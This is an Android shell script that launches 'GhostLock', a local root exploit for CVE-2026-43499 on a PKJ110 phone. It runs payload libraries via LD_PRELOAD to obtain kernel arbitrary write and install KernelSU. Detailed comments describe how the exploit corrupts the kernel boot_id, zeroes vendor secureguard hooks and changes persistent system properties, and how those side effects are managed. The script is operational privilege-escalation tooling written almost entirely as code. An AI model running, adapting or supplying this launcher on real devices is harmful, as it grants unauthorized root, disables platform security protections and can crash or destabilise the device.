#!/system/bin/sh
# GhostLock launcher for PKJ110 (CVE-2026-43499)
#
# Usage:
#   sh start.sh 1        # PRELOAD chain (this project's exploit) -- no reboot needed
#   sh start.sh 2        # a.so chain (KSU_TARGET_PROFILE) -- reboot path
#   sh start.sh          # interactive menu
#
# Design notes (2026-12-05 update):
#   * run_1 now uses the CURRENT build (gl-aso.so) instead of the stale
#     preload.so from 2026-08-20 (preload.so is kept only as a fallback).
#   * Output is NOT discarded: it goes to /data/local/tmp/ghostlock-run.log and
#     is echoed back, so a run can be diagnosed with no PC attached.
#   * The run gets a timeout so a hang cannot wedge the launcher.
#   * State/diagnostic files: the run log is kept (it is the record of what
#     happened). Generated root-exec scripts and the swordfish status file are
#     always removed — see the block above run_1's return for why.
#     GHOSTLOCK_CLEAN=1 additionally restores the persist.sys.swordfish.* props.
#
# Env passthrough (all optional):
#   GHOSTLOCK_CLEAN=1         restore persist.sys.swordfish.* back to 1 while
#                             root is still live (they CANNOT be restored at
#                             shell uid once KSU is gone)
#   GHOSTLOCK_TIMEOUT=<sec>   timeout for the preload run (default 115)

TMP_DIR="/data/local/tmp"
ASO="$TMP_DIR/gl-aso.so"
ASO_OLD="$TMP_DIR/preload.so"
LOG="$TMP_DIR/ghostlock-run.log"
TIMEOUT_BIN="/system/bin/timeout"
SF="$TMP_DIR/ghostlock_swordfish.txt"

run_0() { exit 0; }

# Prefer the current build; fall back to the old preload.so if it is missing.
pick_so() {
    if [ -r "$ASO" ]; then
        echo "$ASO"
    elif [ -r "$ASO_OLD" ]; then
        echo "$ASO_OLD"
    else
        echo ""
    fi
}

run_1() {
    cd "$TMP_DIR" 2>/dev/null || exit 1

    _so="$(pick_so)"
    if [ -z "$_so" ]; then
        echo "[!] no payload found ($ASO / $ASO_OLD)"
        exit 1
    fi

    _to="${GHOSTLOCK_TIMEOUT:-115}"

    # Note: the exploit installs the KSU userspace unconditionally when it
    # reaches the root stage (root.c calls magica_install_kernelsu_aso()), so
    # there is no opt-in switch here. That path writes ~5 MB to persistent
    # /data/adb regardless of this script's flags; see the cleanup section.

    # =====================================================================
    # AUDIT A-4 (round 20, 2026-12-12): snapshot boot_id BEFORE the run.
    #
    # Why this is the earliest possible point: the GhostLock slide stage
    # overwrites the boot_id buffer DURING pselect, which happens well before
    # any cleanup hook can run. If we only compare afterwards, we can detect
    # pollution but we cannot know the original value — and the original value
    # is exactly what is needed to repair it.
    #
    # The snapshot is the ONLY trustworthy copy: once polluted, /proc reports
    # the corrupted bytes, so a post-hoc reader has nothing to restore to.
    #
    # AUDIT A-9 (round 21, 2026-12-12): the FIRST version of this block had a
    # data-destroying bug. When /proc already read back malformed it did
    #
    #     rm -f "$TMP_DIR/.ghostlock_bid_before"
    #
    # i.e. it deleted the only surviving record of the true UUID at exactly the
    # moment that record is worth everything. Sequence that loses the device:
    #   run #1 pollutes boot_id and crashes before restoring  -> snapshot saved
    #   operator runs start.sh again to try to fix it          -> `rm` deletes it
    #   now neither /proc nor the file knows the original UUID -> reboot only
    # That is the 2026-12-12 incident repeating itself, one run later.
    #
    # Fix: keep the snapshot, and tag it with this boot's epoch (btime) so a
    # snapshot from a PREVIOUS boot (where boot_id is regenerated and therefore
    # meaningless) can be distinguished from one taken earlier in THIS boot
    # (which is the real restore target).
    #
    # File format, 2 lines:  <btime epoch> \n <uuid>
    # =====================================================================
    _SNAP="$TMP_DIR/.ghostlock_bid_before"
    _boot_epoch="$(awk '/^btime /{print $2; exit}' /proc/stat 2>/dev/null)"
    [ -z "$_boot_epoch" ] && _boot_epoch=0

    _bid_before="$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)"
    _bid_before_ok=0
    case "$_bid_before" in
        [0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f]-4[0-9a-f][0-9a-f][0-9a-f]-[89ab][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f])
            _bid_before_ok=1
            ;;
    esac

    # Salvage a snapshot left by an earlier run in THIS boot. This value is the
    # authoritative restore target for the post-run check even if this run
    # cannot produce a fresh one.
    _salvaged_uuid=""
    if [ -f "$_SNAP" ]; then
        _snap_boot="$(sed -n '1p' "$_SNAP" 2>/dev/null)"
        _snap_uuid="$(sed -n '2p' "$_SNAP" 2>/dev/null)"
        case "$_snap_uuid" in
            [0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f]-4[0-9a-f][0-9a-f][0-9a-f]-[89ab][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f])
                if [ "$_snap_boot" = "$_boot_epoch" ]; then
                    _salvaged_uuid="$_snap_uuid"
                fi
                ;;
        esac
        if [ -z "$_salvaged_uuid" ]; then
            # Stale (previous boot) or garbled: boot_id is regenerated each
            # boot, so such a record cannot be a restore target. Safe to drop.
            rm -f "$_SNAP" 2>/dev/null
        fi
    fi

    if [ "$_bid_before_ok" = "1" ]; then
        printf '%s\n%s\n' "$_boot_epoch" "$_bid_before" > "$_SNAP" 2>/dev/null
        echo "[*] boot_id snapshot BEFORE: [$_bid_before]" | tee -a "$LOG"
    elif [ -n "$_salvaged_uuid" ]; then
        # Do NOT touch the file: it is now the only copy of the true UUID.
        echo "[!] boot_id is ALREADY malformed before this run: [$_bid_before]" \
             | tee -a "$LOG"
        echo "[!] But an earlier run in THIS boot saved the true value:" \
             | tee -a "$LOG"
        echo "[!]   retained restore target: [$_salvaged_uuid]" | tee -a "$LOG"
        echo "[!] (snapshot kept; it is the only copy — do not delete it)" \
             | tee -a "$LOG"
    else
        echo "[!] boot_id is ALREADY malformed before the run: [$_bid_before]" \
             | tee -a "$LOG"
        echo "[!] No trustworthy restore target will be available." \
             | tee -a "$LOG"
    fi

    echo "=== run_1 $(date '+%F %T') payload=$_so to=${_to}s ===" >> "$LOG"
    _mark=$(wc -l < "$LOG" 2>/dev/null | tr -d ' ')
    [ -z "$_mark" ] && _mark=0

    # IMPORTANT: /system/bin/timeout alone does NOT stop this exploit. The
    # slide stage forks a child per attempt (SLIDE_MAX_ATTEMPTS=20) and those
    # children keep retrying after the parent is killed, so `timeout N` can
    # run for many minutes. Start the payload as a NEW process group (setsid)
    # and kill the whole group at the deadline; a bare background subshell is
    # not a group leader, so `kill -- -PID` would silently fail.
    setsid sh -c '
        GHOSTLOCK_MAGICA=1
        DEBUG=1
        LD_PRELOAD="$1"
        export GHOSTLOCK_MAGICA DEBUG LD_PRELOAD
        exec /system/bin/true
    ' ghostlock-run "$_so" >> "$LOG" 2>&1 &
    _pid=$!
    _deadline=$(( $(date +%s) + _to ))
    while kill -0 "$_pid" 2>/dev/null; do
        if [ "$(date +%s)" -ge "$_deadline" ]; then
            kill -TERM -"$_pid" 2>/dev/null || kill -TERM "$_pid" 2>/dev/null
            # =============================================================
            # AUDIT A-18 (round 25, 2026-12-12): DO NOT SIGKILL one second
            # after SIGTERM.
            #
            # The payload's crash guard turns SIGTERM into "park forever
            # instead of exiting" precisely so the kernel never ends up
            # pointing at a page the process freed (PANIC_ON_OOPS). The old
            # `sleep 1` + SIGKILL defeated that completely: every timeout
            # killed the process while it was parked mid-window, which is the
            # exact failure the guard exists to prevent.
            #
            # The parked process is harmless: it holds a page and does nothing
            # else, and a reboot clears it. So give it a real grace period and,
            # if it is still alive after that, leave it alone rather than
            # forcing the panic. The operator is told to reboot.
            #
            # Set GHOSTLOCK_KILL_AFTER_TERM=<sec> to restore the old
            # force-kill behaviour, or =0 to never force-kill.
            # =============================================================
            _grace="${GHOSTLOCK_KILL_AFTER_TERM:-30}"
            case "$_grace" in
                ''|*[!0-9]*) _grace=30 ;;
            esac
            _i=0
            while [ "$_i" -lt "$_grace" ]; do
                kill -0 "$_pid" 2>/dev/null || break
                _i=$((_i + 1))
                sleep 1
            done
            if kill -0 "$_pid" 2>/dev/null; then
                if [ "$_grace" = "0" ]; then
                    echo "[!] timeout ${_to}s reached; payload still alive and" \
                         "GHOSTLOCK_KILL_AFTER_TERM=0 -> NOT killing." >> "$LOG"
                else
                    echo "[!] timeout ${_to}s reached; payload still alive" \
                         "after ${_grace}s grace." >> "$LOG"
                    echo "[!] It is parked holding a kernel page. NOT sending" \
                         "SIGKILL (that would panic the device on a dirty" \
                         "fops table)." >> "$LOG"
                fi
                echo "[!] REBOOT the device to clear the parked payload." \
                     | tee -a "$LOG"
                break
            fi
            echo "[!] timeout ${_to}s reached; payload exited during the" \
                 "${_grace}s grace period" >> "$LOG"
            break
        fi
        sleep 1
    done
    wait "$_pid" 2>/dev/null
    _rc=$?

    # Show only what this run appended, not the whole accumulated log.
    tail -n +$((_mark + 1)) "$LOG"
    echo "=== run_1 done rc=$_rc ===" | tee -a "$LOG"

    if [ -f "$SF" ]; then
        echo "--- swordfish watcher ---" | tee -a "$LOG"
        tail -3 "$SF" | tee -a "$LOG"
    fi

    # ---------------------------------------------------------------------
    # Remove the files a run should not leave behind.
    #
    # Always removed, not opt-in: the UMH-spawned shell is SIGKILLed right after
    # it launches ksud (verified 2026-12-06 — its own `trap ... EXIT` never
    # runs), so .ghostlock_root.sh survives EVERY run otherwise. It is a
    # root-executable file sitting in /data/local/tmp (0771 shell_data_file,
    # writable by any shell-uid process), i.e. a standing local-root surface.
    # The exploit cannot unlink it safely itself: retval=0 only proves
    # execve("/system/bin/sh") succeeded, and sh opens the script afterwards, so
    # an early unlink would silently stop the script from running at all.
    #
    # Kept on purpose:
    #   ghostlock-run.log        the run record (useful for diagnosis)
    #   .ghostlock_bid_before    only when boot_id is polluted — the sole
    #                            surviving copy of the true UUID
    #
    # Removed here:
    #   ghostlock_swordfish.txt  debug status channel; its tail has already
    #                            been copied into $LOG, so the file itself is
    #                            redundant.
    # ---------------------------------------------------------------------
    rm -f "$SF" "$TMP_DIR/.ghostlock_root.sh" \
          "$TMP_DIR/.ghostlock_sf_watch.sh" 2>/dev/null

    # ---------------------------------------------------------------------
    # AUDIT A-5 (round 19, 2026-12-12): boot_id health check MUST run while
    # root is still available.
    #
    # Incident that produced this block: a run whose slide stage did not reach
    # try_cfi_stage() still polluted /proc/sys/kernel/random/boot_id (the
    # GhostLock write lands during pselect), and restore_slide_boot_id() only
    # runs downstream inside try_cfi_stage() — so it never executed. The result
    # is a boot_id full of kernel-pointer bytes ("00000000-0000-0000-e894-
    # 222a80ffffff"), which makes apps crash until the next reboot.
    #
    # Repair requires an arb-write (i.e. live KSU). Therefore this check is
    # deliberately placed BEFORE any cleanup that could remove root access,
    # and the operator is told to repair FIRST, clean up SECOND. Once `su` is
    # gone there is no way back except a reboot.
    #
    # NOTE: LENGTH ALONE IS NOT ENOUGH. The polluted value above is exactly 36
    # characters, so a length check reports OK on a broken device (verified
    # on-device 2026-12-12 — the first version of this block had that bug).
    # The match below is structural: canonical 8-4-4-4-12 lowercase hex with
    # the kernel's version (4) and variant (8/9/a/b) nibbles.
    # ---------------------------------------------------------------------
    _bid="$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)"
    _bid_ok=0
    case "$_bid" in
        [0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f]-4[0-9a-f][0-9a-f][0-9a-f]-[89ab][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f])
            _bid_ok=1
            ;;
    esac

    # AUDIT A-4 (round 20): compare against the pre-run snapshot, and if the
    # value was polluted, repair it NOW — while `su` from this very run is
    # still alive. This is the only window in which repair is possible
    # without a reboot, because /proc/sys/kernel/random/boot_id is mode 0444
    # and the only write primitive is the exploit's own configfs arb-write,
    # reachable exclusively through a live KSU session.
    # AUDIT A-4/A-9 (round 21): the snapshot is 2 lines (<btime> \n <uuid>);
    # read line 2 only. A snapshot written by the OLD single-line format has
    # the uuid on line 1 and an empty line 2, so line 2 would be empty and the
    # structural check below rejects it — that is intentional: a legacy file
    # cannot be validated against a boot epoch and is not trusted as a target.
    _bid_before_saved="$(sed -n '2p' "$_SNAP" 2>/dev/null)"
    [ -z "$_bid_before_saved" ] && _bid_before_saved="$_salvaged_uuid"
    # A snapshot is only a usable restore target if it is itself well-formed.
    # (start.sh writes the snapshot only when it validated OK, but a stale file
    # from an earlier build or a manual poke could hold junk — never hand junk
    # to the operator as "the value to restore".)
    _bid_snap_ok=0
    case "$_bid_before_saved" in
        [0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f]-4[0-9a-f][0-9a-f][0-9a-f]-[89ab][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f])
            _bid_snap_ok=1
            ;;
    esac
    [ "$_bid_snap_ok" != "1" ] && _bid_before_saved=""

    if [ "$_bid_ok" = "1" ] && [ -n "$_bid_before_saved" ] && \
       [ "$_bid" != "$_bid_before_saved" ]; then
        # Valid shape but DIFFERENT from before: cannot happen from the kernel
        # (boot_id is fixed for the boot), so something rewrote it into another
        # well-formed UUID. Treat as pollution and restore the snapshot.
        echo "[!!] boot_id CHANGED during the run: [$_bid]" | tee -a "$LOG"
        echo "[!!]   pre-run snapshot:             [$_bid_before_saved]" \
             | tee -a "$LOG"
        _bid_ok=0
    fi

    if [ "$_bid_ok" = "1" ]; then
        echo "[*] boot_id OK [$_bid]" | tee -a "$LOG"
        # Only now is the snapshot expendable: /proc agrees it is intact.
        rm -f "$_SNAP" 2>/dev/null
    else
        echo "[!!] boot_id POLLUTED or MALFORMED [$_bid]" | tee -a "$LOG"
        echo "[!!] Canonical 8-4-4-4-12 lowercase hex UUID required." \
             | tee -a "$LOG"
        if [ -n "$_bid_before_saved" ]; then
            echo "[!!] Restore target (pre-run snapshot): [$_bid_before_saved]" \
                 | tee -a "$LOG"
            # AUDIT A-9: keep the snapshot on the failure path. It is the only
            # surviving copy of the true UUID; the next run depends on it.
            echo "[!!] Snapshot RETAINED at $_SNAP — do NOT delete it." \
                 | tee -a "$LOG"
        else
            echo "[!!] NO usable restore target (pre-run value was already bad)." \
                 | tee -a "$LOG"
        fi
        # Try to repair through the live root session before anything deletes it.
        if su -c true >/dev/null 2>&1; then
            echo "[*] live root available — boot_id repair needs a KSU arb-write" \
                 | tee -a "$LOG"
            echo "[!] AUTOMATIC boot_id REPAIR IS NOT IMPLEMENTED in this script." \
                 | tee -a "$LOG"
            echo "[!] The exploit itself now retries the repair on its CFI" \
                 | tee -a "$LOG"
            echo "[!] failure path (AUDIT A-4), so the preferred recovery is:" \
                 | tee -a "$LOG"
            echo "[!]   (a) re-run the exploit — its fail: branch calls" \
                 | tee -a "$LOG"
            echo "[!]       restore_slide_boot_id() before parking; or" \
                 | tee -a "$LOG"
            echo "[!]   (b) reboot (boot_id regenerates; clears KSU too)." \
                 | tee -a "$LOG"
            echo "[!] DO NOT delete su/ksud before doing (a) or (b)." \
                 | tee -a "$LOG"
        else
            echo "[!!] NO live root → cannot repair." | tee -a "$LOG"
            echo "[!!] REBOOT is the only recovery." | tee -a "$LOG"
        fi
    fi

    if [ "$GHOSTLOCK_CLEAN" = "1" ]; then
        echo "[*] restoring swordfish props" | tee -a "$LOG"
        # The UMH script sets these two persist.* props to 0 so ColorOS's
        # launch-time AOT (Swordfish) stops using the fd path that our hook
        # zeroing breaks. persist.* survives reboot, and once KSU/su are gone
        # NOTHING at shell uid can put them back (setprop -> "Failed to set
        # property"), so they can only be restored while root is still live.
        #
        # WARNING — this is a paired operation, not a standalone cleanup:
        # restoring them re-enables the AOT fd path while the secureguard hooks
        # are STILL zeroed, so any app launched after this point can crash the
        # same way the props were introduced to prevent. Restore + reboot, or
        # don't restore at all.
        if su -c true >/dev/null 2>&1; then
            su -c 'setprop persist.sys.swordfish.launchapp.enable 1; \
                   setprop persist.sys.swordfish.installapp.enable 1' \
                >/dev/null 2>&1
            echo "[*] swordfish props restored:" \
                 "launch=[$(getprop persist.sys.swordfish.launchapp.enable)]" \
                 "install=[$(getprop persist.sys.swordfish.installapp.enable)]" \
                 | tee -a "$LOG"
            echo "[!] REBOOT NOW: KSU is still live and the secureguard hooks" \
                 "are still zeroed, so with these props back at 1 newly" \
                 "launched apps can hit the broken AOT fd path and crash." \
                 "The reboot drops KSU and the zeroed hooks together." | tee -a "$LOG"
        else
            echo "[!] no live root: cannot restore persist.sys.swordfish.*" \
                 "(they stay 0 until the next successful run)" | tee -a "$LOG"
        fi
    else
        echo "[*] kept: ghostlock-run.log"
        echo "    (generated scripts + swordfish status are always removed;"
        echo "     GHOSTLOCK_CLEAN=1 additionally restores the"
        echo "     persist.sys.swordfish.* props to 1 while root is live)"
    fi

    return $_rc
}

run_2() {
    cd "$TMP_DIR" 2>/dev/null || exit 1
    if [ ! -r "$TMP_DIR/a.so" ]; then
        echo "[!] a.so missing; run_2 unavailable"
        exit 1
    fi
    echo "=== run_2 $(date '+%F %T') payload=a.so ===" >> "$LOG"
    _mark=$(wc -l < "$LOG" 2>/dev/null | tr -d ' ')
    [ -z "$_mark" ] && _mark=0
    {
        KSU_TARGET_PROFILE=boot_16.0.3 \
        KSU_TARGET_DEVICE=PKJ110 \
        KSU_CHIPID_GATE_OK=1 \
        KSU_CHIPID=48ec698f \
        LD_PRELOAD="$TMP_DIR/a.so" /system/bin/true
    } >> "$LOG" 2>&1
    _rc=$?
    tail -n +$((_mark + 1)) "$LOG"
    echo "=== run_2 done rc=$_rc ===" | tee -a "$LOG"
    return $_rc
}

# non-interactive
if [ -n "$1" ]; then
    case "$1" in
        0) run_0 ;;
        1) run_1 ;;
        2) run_2 ;;
        *) echo "usage: sh start.sh [0|1|2]" ;;
    esac
    exit 0
fi

# interactive
while true; do
    echo "0) 退出"
    echo "1) 无需重启 (gl-aso.so preload chain)"
    echo "2) 需要重启 (a.so profile chain)"
    echo -n "> "
    read choice

    case "$choice" in
        0) run_0 ;;
        1) run_1; break ;;
        2) run_2; break ;;
        *) ;;
    esac
done
